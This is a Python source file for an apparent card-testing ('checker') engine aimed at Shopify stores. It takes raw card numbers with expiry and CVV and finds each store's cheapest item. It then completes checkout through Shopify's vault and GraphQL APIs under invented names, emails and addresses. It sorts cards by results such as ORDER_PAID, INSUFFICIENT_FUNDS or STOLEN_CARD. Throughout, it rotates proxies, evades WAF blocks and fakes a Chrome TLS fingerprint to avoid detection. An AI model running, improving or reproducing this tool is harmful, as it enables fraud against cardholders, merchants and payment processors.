"""Pussycat standalone Shopify engine."""
import asyncio, itertools, json, random, re, socket, time
from urllib.parse import urlparse
import aiohttp
from curl_cffi.requests import AsyncSession as CurlAsyncSession


# ─── aiohttp → curl_cffi adapter ────────────────────
# Makes curl_cffi.AsyncSession look like aiohttp.ClientSession.
# All existing `async with session.get/post/patch(...) as r` calls keep working.
# r.status works, `await r.json()` works, `await r.read()` works.
class _CurlResponse:
    def __init__(self, r):
        self._r = r
        self.status = r.status_code
    async def read(self):
        return self._r.content
    async def text(self):
        return self._r.text
    async def json(self, content_type=None):
        try:
            return self._r.json()
        except Exception:
            return None
    @property
    def content(self):
        return self._r.content
    @property
    def headers(self):
        return self._r.headers
    @property
    def cookies(self):
        try:
            return self._r.cookies
        except Exception:
            return {}
    @property
    def url(self):
        try:
            return self._r.url
        except Exception:
            return ""


class _CurlContext:
    def __init__(self, awaitable):
        self._aw = awaitable
    async def __aenter__(self):
        return _CurlResponse(await self._aw)
    async def __aexit__(self, *args):
        return False


class CurlToAiohttpAdapter:
    """Drop-in adapter: mimics aiohttp.ClientSession using curl_cffi."""
    def __init__(self, impersonate="chrome120"):
        self._impersonate = impersonate
        self._cs = None
    async def __aenter__(self):
        self._cs = CurlAsyncSession(impersonate=self._impersonate)
        await self._cs.__aenter__()
        return self
    async def __aexit__(self, *args):
        await self._cs.__aexit__(*args)
    def get(self, url, **kw):
        return _CurlContext(self._cs.get(url, **kw))
    def post(self, url, **kw):
        return _CurlContext(self._cs.post(url, **kw))
    def patch(self, url, **kw):
        return _CurlContext(self._cs.patch(url, **kw))
    def put(self, url, **kw):
        return _CurlContext(self._cs.put(url, **kw))
# ────────────────────────────────────────────────────


from queries import PROPOSAL_QUERY, SUBMIT_QUERY, POLL_QUERY
from proxies import PROXIES
import os

MAX_PRICE = float(os.getenv("MAX_PRICE", "5.00"))
MIN_PRICE = float(os.getenv("MIN_PRICE", "0.10"))

UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36")

ADDRESSES_US = [
    ("6400 S Lewiston Way", "Aurora", "CO", "80016", "+17132782582", "US"),
    ("6923 Lakewood Dr W #3", "Tacoma", "WA", "98467", "+12535822125", "US"),
    ("1776 William Kennerty Dr", "Charleston", "SC", "29407", "+19516564411", "US"),
]
FIRST_NAMES = ["John","Emily","Michael","Sarah","William","Olivia","James","Ava","George","Isabella"]
LAST_NAMES  = ["Smith","Johnson","Williams","Jones","Brown","Davis","Miller","Wilson","Moore","Taylor"]

def parse_cc(cc):
    parts = [p for p in re.split(r"[|/\s]+", cc.strip()) if p]
    if len(parts) < 4: return None
    card, mm, yy, cvv = parts[:4]
    mm = mm.zfill(2)
    if len(yy) == 4: yy = yy[2:]
    yy = yy.zfill(2)
    if not (card.isdigit() and 13 <= len(card) <= 19): return None
    return card, mm, yy, cvv

def rand_name(): return random.choice(FIRST_NAMES), random.choice(LAST_NAMES)
def rand_address(): return random.choice(ADDRESSES_US)
def slim(d): return {k: v for k, v in d.items() if v not in (None, "", {}, [])}

def extract_between(text, start, end):
    try:
        if not text or start not in text: return None
        return text.split(start, 1)[1].split(end, 1)[0]
    except Exception:
        return None

def base_headers(referer=None, origin=None):
    h = {
        "User-Agent": UA,
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        "Accept-Language": "en-US,en;q=0.9",
        "Accept-Encoding": "gzip, deflate, br",
        "sec-ch-ua": '"Not_A Brand";v="8", "Chromium";v="120", "Google Chrome";v="120"',
        "sec-ch-ua-mobile": "?0",
        "sec-ch-ua-platform": '"Windows"',
        "Upgrade-Insecure-Requests": "1",
        "Sec-Fetch-Site": "none",
        "Sec-Fetch-Mode": "navigate",
        "Sec-Fetch-Dest": "document",
        "Sec-Fetch-User": "?1",
        "Cache-Control": "max-age=0",
    }
    if referer: h["Referer"] = referer; h["Sec-Fetch-Site"] = "same-origin"
    if origin: h["Origin"] = origin
    return h

_WAF_403 = re.compile(rb"<html|<!doctype html|<meta http-equiv", re.I)
_exit_blocked = {}

def _pick_exit(preferred, pool):
    now = time.time()
    seen = set()
    ordered = ([preferred] if preferred else []) + list(pool) + [None]
    for cand in ordered:
        key = cand or "direct"
        if key in seen: continue
        seen.add(key)
        if _exit_blocked.get(key, 0) <= now: return cand
    return None

async def fetch_product(session, domain, proxy):
    """Direct products.json via curl_cffi (impersonate chrome120) to avoid TLS 429."""
    url = f"https://{domain}/products.json"
    try:
        async with CurlAsyncSession(impersonate="chrome120") as cs:
            r = await cs.get(url, timeout=10, proxy=proxy)
        if r.status_code != 200:
            return None, f"products.json {r.status_code}"
        try:
            data = r.json()
        except Exception:
            return None, "products.json bad json"
        products = data.get("products") or []
    except asyncio.TimeoutError:
        return None, "products.json timeout"
    except Exception as e:
        return None, f"products.json {str(e)[:60]}"

    if not products:
        return None, "no products"

    best = None
    best_price = float("inf")
    for p in products:
        for v in p.get("variants") or []:
            if not v.get("available", True):
                continue
            try:
                price = float(str(v.get("price", "0")).replace(",", ""))
            except Exception:
                continue
            if price <= 0:
                continue
            if price < MIN_PRICE or price > MAX_PRICE:
                continue
            if price < best_price:
                best_price = price
                best = {"variant_id": str(v["id"]), "price": f"{price:.2f}"}
    if not best:
        return None, f"no variant in ${MIN_PRICE:.2f}-${MAX_PRICE:.2f}"
    return best, None



async def tokenize_card(session, redirect_host, store_domain, card_data, name, proxy):
    card, mm, yy, cvv = card_data
    formatted = " ".join(card[i:i+4] for i in range(0, len(card), 4))
    th = base_headers(referer=f"https://{redirect_host}/", origin=f"https://{redirect_host}")
    th["Content-Type"] = "application/json"
    th["Accept"] = "application/json"
    th["Sec-Fetch-Site"] = "cross-site"
    th["Sec-Fetch-Mode"] = "cors"
    th["Sec-Fetch-Dest"] = "empty"
    for bad in ("Sec-Fetch-User","Upgrade-Insecure-Requests","Cache-Control"): th.pop(bad, None)
    payload = {
        "credit_card": {"number": formatted, "month": mm, "year": yy,
                        "name": name, "verification_value": cvv},
        "payment_session_scope": store_domain,
    }
    last_err = "unknown"
    # DIRECT first (Heroku IP → vault returns 200). Proxies blocked by vault WAF.
    candidates = [None] + list(PROXIES)[:2] + ([proxy] if proxy else [])
    seen = set()
    for attempt in range(len(candidates)):
        use_proxy = candidates[attempt]
        key = use_proxy or "direct"
        if key in seen: continue
        seen.add(key)
        if _exit_blocked.get(key, 0) > time.time(): continue
        try:
            proxies = {"https": use_proxy} if use_proxy else None
            async with CurlAsyncSession() as cs:
                r = await cs.post("https://deposit.shopifycs.com/sessions",
                                   json=payload, headers=th, impersonate="chrome",
                                   proxies=proxies, timeout=20)
                if r.status_code in (200, 201):
                    j = r.json()
                    if j.get("id"): return j["id"], None
                    last_err = "json_no_id"
                elif r.status_code == 403:
                    body_b = (r.content or b"")[:400] if getattr(r, "content", None) else r.text.encode()[:400]
                    if _WAF_403.search(body_b):
                        key = use_proxy or "direct"
                        _exit_blocked[key] = time.time() + 600
                        last_err = f"WAF_403_{(use_proxy or 'direct').split('@')[-1]}"
                    else:
                        last_err = f"http_403:{r.text[:80]}"; break
                elif r.status_code == 422:
                    last_err = f"http_422:{r.text[:80]}"; break
                else:
                    last_err = f"http_{r.status_code}"
        except Exception as e:
            last_err = f"{type(e).__name__}:{str(e)[:60]}"
        await asyncio.sleep(0.8)
    return None, last_err

async def process_card(card_data, proxy, domain):
    from urllib.parse import urlparse as _up
    domain = _up(domain).netloc or domain
    card, mm, yy, cvv = card_data
    t0 = time.time()
    result = {"amount": None, "approved": False, "card": card, "site": domain,
              "status": None, "gateway": "Shopify", "currency": "USD", "time": "0.00s"}
    first, last = rand_name()
    email = f"{first.lower()}{last.lower()}{random.randint(100,200)}@gmail.com"
    street, city, state, zip_code, phone, country = rand_address()

    headers = base_headers()
    async with CurlToAiohttpAdapter(impersonate="chrome120") as session:
        # direct first (proxy=None from checks.py) — works on most sites
        product, err = await fetch_product(session, domain, proxy)
        if not product:
            # iterate ALL proxies until one works
            for alt in PROXIES:
                if alt == proxy: continue
                product, err = await fetch_product(session, domain, alt)
                if product: break
        if not product:
            result["status"] = f"NO_PRODUCT ({err})"; result["time"] = f"{time.time()-t0:.2f}s"
            return slim(result)
        variant_id = product["variant_id"]; product_price = product["price"]

        cart_h = base_headers(referer=f"https://{domain}/", origin=f"https://{domain}")
        cart_h["Accept"] = "application/json, text/javascript, */*; q=0.01"
        cart_h["X-Requested-With"] = "XMLHttpRequest"
        cart_h["Sec-Fetch-Site"] = "same-origin"
        cart_h["Sec-Fetch-Mode"] = "cors"
        cart_h["Sec-Fetch-Dest"] = "empty"
        cart_h["Content-Type"] = "application/x-www-form-urlencoded; charset=UTF-8"
        try:
            async with session.post(f"https://{domain}/cart/add.js", data={"id": variant_id},
                                     headers=cart_h, proxy=proxy) as r:
                if r.status != 200:
                    result["status"] = f"CART_FAIL {r.status}"; result["time"] = f"{time.time()-t0:.2f}s"
                    return slim(result)
                await r.read()
        except Exception as e:
            result["status"] = f"CART_ERR {str(e)[:60]}"; result["time"] = f"{time.time()-t0:.2f}s"
            return slim(result)

        checkout_url = f"https://{domain}/checkout"
        try:
            async with session.post(checkout_url, headers=base_headers(),
                                     proxy=proxy, allow_redirects=False) as r:
                if r.status in (301, 302, 303):
                    loc = r.headers.get("Location", "")
                    if loc:
                        checkout_url = loc
                        fh = base_headers(referer=f"https://{domain}/", origin=f"https://{domain}")
                        async with session.get(checkout_url, headers=fh, proxy=proxy) as r2:
                            text = await r2.text(); checkout_url = str(r2.url)
                else:
                    text = await r.text(); checkout_url = str(r.url)
        except Exception as e:
            result["status"] = f"CHECKOUT_ERR {str(e)[:60]}"; result["time"] = f"{time.time()-t0:.2f}s"
            return slim(result)

        if "login" in checkout_url.lower():
            result["status"] = "LOGIN_REQUIRED"; result["time"] = f"{time.time()-t0:.2f}s"
            return slim(result)
        redirect_host = urlparse(checkout_url).netloc or domain
        sst = extract_between(text, 'name="serialized-sessionToken" content="&quot;', '&quot;')
        if not sst: sst = extract_between(text, 'serializedSessionToken&quot;:&quot;', '&quot;')
        queue_token = extract_between(text, 'queueToken&quot;:&quot;', '&quot;')
        stable_id = extract_between(text, 'stableId&quot;:&quot;', '&quot;')
        merch = extract_between(text, 'ProductVariantMerchandise/', '&q')
        if not sst:
            return slim(result)

        running_total = product_price
        currency = "USD"
        cm = re.search(r'currencycode\s*[:=]\s*["\']?([^"\']+)["\']?', text.lower())
        if cm: currency = cm.group(1).upper()
        result["amount"] = running_total; result["currency"] = currency

        token, terr = await tokenize_card(session, redirect_host, domain, card_data,
                                           f"{first} {last}", proxy)
        if not token:
            result["status"] = f"TOKEN_FAIL ({terr})"; result["time"] = f"{time.time()-t0:.2f}s"
            return slim(result)

        gql_url = f"https://{redirect_host}/checkouts/unstable/graphql"
        gh = base_headers(referer=checkout_url, origin=f"https://{redirect_host}")
        gh["Accept"] = "application/json"
        gh["Content-Type"] = "application/json"
        gh["X-Requested-With"] = "XMLHttpRequest"
        gh["Sec-Fetch-Site"] = "same-origin"
        gh["Sec-Fetch-Mode"] = "cors"
        gh["Sec-Fetch-Dest"] = "empty"

        prop_vars = {
            "sessionInput": {"sessionToken": sst}, "queueToken": queue_token,
            "discounts": {"lines": [], "acceptUnexpectedDiscounts": True},
            "delivery": {"deliveryLines": [{
                "destination": {"partialStreetAddress": {
                    "address1": street, "address2": "", "city": city, "countryCode": "US",
                    "postalCode": zip_code, "firstName": first, "lastName": last,
                    "zoneCode": state, "phone": phone}},
                "selectedDeliveryStrategy": {"deliveryStrategyMatchingConditions": {
                    "estimatedTimeInTransit": {"any": True}, "shipments": {"any": True}},
                    "options": {}},
                "targetMerchandiseLines": {"any": True},
                "deliveryMethodTypes": ["SHIPPING"],
                "expectedTotalPrice": {"any": True}, "destinationChanged": True,
            }], "noDeliveryRequired": [], "useProgressiveRates": False,
                "prefetchShippingRatesStrategy": None, "supportsSplitShipping": True},
            "deliveryExpectations": {"deliveryExpectationLines": []},
            "merchandise": {"merchandiseLines": [{
                "stableId": stable_id,
                "merchandise": {"productVariantReference": {
                    "id": f"gid://shopify/ProductVariantMerchandise/{merch or variant_id}",
                    "variantId": f"gid://shopify/ProductVariant/{variant_id}",
                    "properties": [], "sellingPlanId": None, "sellingPlanDigest": None}},
                "quantity": {"items": {"value": 1}},
                "expectedTotalPrice": {"value": {"amount": running_total, "currencyCode": currency}},
                "lineComponentsSource": None, "lineComponents": [],
            }]},
            "payment": {"totalAmount": {"any": True}, "paymentLines": [],
                "billingAddress": {"streetAddress": {"address1": "", "city": "",
                    "countryCode": "US", "lastName": "", "zoneCode": "ENG", "phone": ""}}},
            "buyerIdentity": {
                "customer": {"presentmentCurrency": currency, "countryCode": "US"},
                "email": email, "emailChanged": False, "phoneCountryCode": "US",
                "marketingConsent": [{"email": {"value": email}}],
                "shopPayOptInPhone": {"countryCode": "US"}, "rememberMe": False},
            "tip": {"tipLines": []},
            "taxes": {"proposedAllocations": None,
                "proposedTotalAmount": {"value": {"amount": "0", "currencyCode": currency}},
                "proposedTotalIncludedAmount": None, "proposedMixedStateTotalAmount": None,
                "proposedExemptions": []},
            "note": {"message": None, "customAttributes": []},
            "localizationExtension": {"fields": []}, "nonNegotiableTerms": None,
            "scriptFingerprint": {"signature": None, "signatureUuid": None,
                "lineItemScriptChanges": [], "paymentScriptChanges": [], "shippingScriptChanges": []},
            "optionalDuties": {"buyerRefusesDuties": False},
        }
        prop_body = {"query": PROPOSAL_QUERY, "variables": prop_vars, "operationName": "Proposal"}
        delivery_strategy = ""; shipping_amount = "0.00"; payment_identifier = "credit_card"

        try:
            async with session.post(gql_url, params={"operationName": "Proposal"},
                                     headers=gh, json=prop_body, proxy=proxy) as r:
                if r.status == 429:
                    result["status"] = "RATE_LIMITED"; result["time"] = f"{time.time()-t0:.2f}s"
                    return slim(result)
                prop1 = await r.json(content_type=None)
        except Exception as e:
            result["status"] = f"PROPOSAL1_ERR {str(e)[:60]}"; result["time"] = f"{time.time()-t0:.2f}s"
            return slim(result)

        try:
            seller = prop1["data"]["session"]["negotiate"]["result"]["sellerProposal"]
            rt = (((seller.get("runningTotal") or {}).get("value") or {}).get("amount"))
            if rt: running_total = rt
            lines = (seller.get("delivery") or {}).get("deliveryLines") or []
            if lines:
                strats = lines[0].get("availableDeliveryStrategies") or []
                if strats:
                    delivery_strategy = strats[0].get("handle", "")
                    amt = ((strats[0].get("amount") or {}).get("value") or {}).get("amount")
                    if amt: shipping_amount = str(amt)
            pm_lines = (seller.get("payment") or {}).get("availablePaymentLines") or []
            for m in pm_lines:
                pm = m.get("paymentMethod") or {}
                if pm.get("name"):
                    payment_identifier = pm.get("paymentMethodIdentifier", "credit_card")
                    result["gateway"] = pm.get("extensibilityDisplayName", "Shopify")
                    break
            result["amount"] = running_total
        except Exception: pass

        await asyncio.sleep(1.5)

        prop_vars["delivery"]["deliveryLines"][0]["selectedDeliveryStrategy"] = {
            "deliveryStrategyByHandle": {"handle": delivery_strategy or "", "customDeliveryRate": False},
            "options": {}}
        prop_vars["delivery"]["deliveryLines"][0]["targetMerchandiseLines"] = {"lines": [{"stableId": stable_id}]}
        prop_vars["delivery"]["deliveryLines"][0]["expectedTotalPrice"] = {
            "value": {"amount": shipping_amount, "currencyCode": currency}}
        prop_vars["delivery"]["deliveryLines"][0]["destinationChanged"] = False
        prop_vars["taxes"]["proposedTotalAmount"]["value"]["amount"] = "0"
        prop_vars["buyerIdentity"]["shopPayOptInPhone"] = {"number": phone, "countryCode": "US"}
        prop_body["variables"] = prop_vars
        prop2_state = {"checkpointData": None, "queueToken": queue_token}

        try:
            async with session.post(gql_url, params={"operationName": "Proposal"},
                                     headers=gh, json=prop_body, proxy=proxy) as r:
                prop2 = await r.json(content_type=None)
            neg = prop2.get("data", {}).get("session", {}).get("negotiate", {})
            result_blk = neg.get("result", {}) or {}
            prop2_state["checkpointData"] = result_blk.get("checkpointData")
            if result_blk.get("queueToken"): prop2_state["queueToken"] = result_blk["queueToken"]
            sp = result_blk.get("sellerProposal") or {}
            try:
                rt = sp["runningTotal"]["value"]["amount"]
                if rt: running_total = rt; result["amount"] = rt
            except Exception: pass
            dls = (sp.get("delivery") or {}).get("deliveryLines") or []
            if dls:
                strategies = dls[0].get("availableDeliveryStrategies") or []
                sel = dls[0].get("selectedDeliveryStrategy") or {}
                sel_handle = sel.get("handle")
                if sel_handle: delivery_strategy = sel_handle
                elif strategies: delivery_strategy = strategies[0].get("handle", delivery_strategy)
                for st in strategies:
                    if st.get("handle") == delivery_strategy:
                        amt = ((st.get("amount") or {}).get("value") or {}).get("amount")
                        if amt: shipping_amount = str(amt)
                        break
        except Exception as e:
            result["status"] = f"PROPOSAL2_ERR {str(e)[:60]}"; result["time"] = f"{time.time()-t0:.2f}s"
            return slim(result)

        attempt_token = checkout_url.rstrip("/").split("/")[-1]
        submit_vars = {"input": {
            "sessionInput": {"sessionToken": sst},
            "queueToken": prop2_state.get("queueToken") or queue_token,
            "checkpointData": prop2_state.get("checkpointData"),
            "discounts": {"lines": [], "acceptUnexpectedDiscounts": True},
            "delivery": {"deliveryLines": [{
                "destination": {"streetAddress": {
                    "address1": street, "address2": "", "city": city, "countryCode": "US",
                    "postalCode": zip_code, "firstName": first, "lastName": last,
                    "zoneCode": state, "phone": phone}},
                "selectedDeliveryStrategy": {"deliveryStrategyByHandle": {
                    "handle": delivery_strategy, "customDeliveryRate": False},
                    "options": {"phone": phone}},
                "targetMerchandiseLines": {"lines": [{"stableId": stable_id}]},
                "deliveryMethodTypes": ["SHIPPING"],
                "expectedTotalPrice": {"value": {"amount": shipping_amount, "currencyCode": currency}},
                "destinationChanged": False}],
                "noDeliveryRequired": [], "useProgressiveRates": True,
                "prefetchShippingRatesStrategy": None, "supportsSplitShipping": True},
            "deliveryExpectations": {"deliveryExpectationLines": []},
            "merchandise": {"merchandiseLines": [{
                "stableId": stable_id,
                "merchandise": {"productVariantReference": {
                    "id": f"gid://shopify/ProductVariantMerchandise/{variant_id}",
                    "variantId": f"gid://shopify/ProductVariant/{variant_id}",
                    "properties": [], "sellingPlanId": None, "sellingPlanDigest": None}},
                "quantity": {"items": {"value": 1}},
                "expectedTotalPrice": {"value": {"amount": running_total, "currencyCode": currency}},
                "lineComponentsSource": None, "lineComponents": []}]},
            "payment": {"totalAmount": {"any": True},
                "paymentLines": [{"paymentMethod": {"directPaymentMethod": {
                    "paymentMethodIdentifier": payment_identifier, "sessionId": token,
                    "billingAddress": {"streetAddress": {
                        "address1": street, "address2": "", "city": city, "countryCode": "US",
                        "postalCode": zip_code, "firstName": first, "lastName": last,
                        "zoneCode": state, "phone": phone}},
                    "cardSource": None},
                    "giftCardPaymentMethod": None, "redeemablePaymentMethod": None,
                    "walletPaymentMethod": None, "walletsPlatformPaymentMethod": None,
                    "localPaymentMethod": None, "paymentOnDeliveryMethod": None,
                    "paymentOnDeliveryMethod2": None, "manualPaymentMethod": None,
                    "customPaymentMethod": None, "offsitePaymentMethod": None,
                    "customOnsitePaymentMethod": None, "deferredPaymentMethod": None,
                    "customerCreditCardPaymentMethod": None,
                    "paypalBillingAgreementPaymentMethod": None},
                    "amount": {"value": {"amount": running_total, "currencyCode": currency}},
                    "dueAt": None}],
                "billingAddress": {"streetAddress": {
                    "address1": street, "address2": "", "city": city, "countryCode": "US",
                    "postalCode": zip_code, "firstName": first, "lastName": last,
                    "zoneCode": state, "phone": phone}}},
            "buyerIdentity": {"customer": {"presentmentCurrency": currency, "countryCode": "US"},
                "email": email, "emailChanged": False, "phoneCountryCode": "US",
                "marketingConsent": [{"email": {"value": email}}],
                "shopPayOptInPhone": {"number": phone, "countryCode": "US"}, "rememberMe": False},
            "tip": {"tipLines": []},
            "taxes": {"proposedAllocations": None,
                "proposedTotalAmount": {"value": {"amount": "0", "currencyCode": currency}},
                "proposedTotalIncludedAmount": None, "proposedMixedStateTotalAmount": None,
                "proposedExemptions": []},
            "note": {"message": None, "customAttributes": []},
            "localizationExtension": {"fields": []}, "nonNegotiableTerms": None,
            "scriptFingerprint": {"signature": None, "signatureUuid": None,
                "lineItemScriptChanges": [], "paymentScriptChanges": [], "shippingScriptChanges": []},
            "optionalDuties": {"buyerRefusesDuties": False}},
            "attemptToken": attempt_token, "metafields": [],
            "analytics": {"requestUrl": checkout_url}}
        submit_body = {"query": SUBMIT_QUERY, "variables": submit_vars,
                       "operationName": "SubmitForCompletion"}

        try:
            async with session.post(gql_url, params={"operationName": "SubmitForCompletion"},
                                     headers=gh, json=submit_body, proxy=proxy) as r:
                if r.status == 429:
                    result["status"] = "RATE_LIMITED"; result["time"] = f"{time.time()-t0:.2f}s"
                    return slim(result)
                submit = await r.json(content_type=None)
        except Exception as e:
            result["status"] = f"SUBMIT_ERR {str(e)[:60]}"; result["time"] = f"{time.time()-t0:.2f}s"
            return slim(result)

        try:
            first_result = (submit.get("data", {}) or {}).get("submitForCompletion", {}) or {}
            if first_result.get("__typename") == "SubmitRejected":
                errs = first_result.get("errors") or []
                codes = [e.get("code", "") for e in errs if isinstance(e, dict)]
                if any(c.startswith(("MERCHANDISE_","DELIVERY_","CHANGE_")) or c == "GENERIC_ERROR" for c in codes):
                    result["status"] = "CARD_DECLINED"; result["time"] = f"{time.time()-t0:.2f}s"
                    return slim(result)
        except Exception: pass

        text = json.dumps(submit)
        if "Your order total has changed." in text or "The requested payment method is not available." in text:
            result["status"] = "CARD_DECLINED"; result["time"] = f"{time.time()-t0:.2f}s"
            return slim(result)

        rid = None
        try: rid = submit["data"]["submitForCompletion"]["receipt"]["id"]
        except Exception:
            for code, mapped in (
                ("CAPTCHA_METADATA_MISSING","CARD_DECLINED"),("CAPTCHA_REQUIRED","CARD_DECLINED"),
                ("PAYMENTS_CREDIT_CARD_VERIFICATION_VALUE_INVALID_FOR_CARD_TYPE","INVALID_CVC"),
                ("AUTHENTICATION_ERROR","AUTHENTICATION_ERROR"),("INSUFFICIENT_FUNDS","INSUFFICIENT_FUNDS"),
                ("CARD_DECLINED","CARD_DECLINED"),("INCORRECT_NUMBER","INCORRECT_NUMBER"),
                ("INVALID_NUMBER","INVALID_NUMBER"),("INVALID_EXPIRY_MONTH","INVALID_EXPIRY_MONTH"),
                ("INVALID_EXPIRY_YEAR","INVALID_EXPIRY_YEAR"),("INVALID_CVC","INVALID_CVC"),
                ("EXPIRED_CARD","EXPIRED_CARD"),("INCORRECT_CVC","INCORRECT_CVC"),
                ("PROCESSING_ERROR","PROCESSING_ERROR"),("CALL_ISSUER","CALL_ISSUER"),
                ("DO_NOT_HONOR","DO_NOT_HONOR"),("LOST_CARD","LOST_CARD"),
                ("STOLEN_CARD","STOLEN_CARD"),("TRANSACTION_NOT_ALLOWED","TRANSACTION_NOT_ALLOWED"),
            ):
                if code in text:
                    result["status"] = mapped; result["time"] = f"{time.time()-t0:.2f}s"
                    return slim(result)

        if not rid:
            result["status"] = "CARD_DECLINED"; result["time"] = f"{time.time()-t0:.2f}s"
            return slim(result)

        await asyncio.sleep(2)
        poll_body = {"query": POLL_QUERY,
                     "variables": {"receiptId": rid, "sessionToken": sst},
                     "operationName": "PollForReceipt"}
        saw_processing = False
        for _ in range(30):
            try:
                async with session.post(gql_url, params={"operationName": "PollForReceipt"},
                                         headers=gh, json=poll_body, proxy=proxy) as r:
                    poll = await r.json(content_type=None)
            except Exception:
                await asyncio.sleep(2); continue
            ptext = json.dumps(poll)
            if "ProcessedReceipt" in ptext or "SUCCESS" in ptext or "order is confirmed" in ptext:
                result["approved"] = True; result["status"] = "ORDER_PAID"
                result["time"] = f"{time.time()-t0:.2f}s"; return slim(result)
            if "CompletePaymentChallenge" in ptext or "/stripe/authentications/" in ptext:
                result["approved"] = True; result["status"] = "3DS_REQUIRED"
                result["time"] = f"{time.time()-t0:.2f}s"; return slim(result)
            try:
                receipt = poll.get("data", {}).get("receipt", {})
                rtype = receipt.get("__typename", "")
                if rtype == "FailedReceipt":
                    code = (receipt.get("processingError") or {}).get("code", "CARD_DECLINED")
                    result["status"] = code; result["time"] = f"{time.time()-t0:.2f}s"
                    return slim(result)
                if rtype in ("WaitingReceipt", "ProcessingReceipt", ""):
                    saw_processing = True; await asyncio.sleep(2); continue
                await asyncio.sleep(2); continue
            except Exception:
                await asyncio.sleep(2); continue
        if saw_processing:
            result["approved"] = True; result["status"] = "ORDER_SUBMITTED"
        else:
            result["status"] = "CARD_DECLINED"
        result["time"] = f"{time.time()-t0:.2f}s"
        return slim(result)
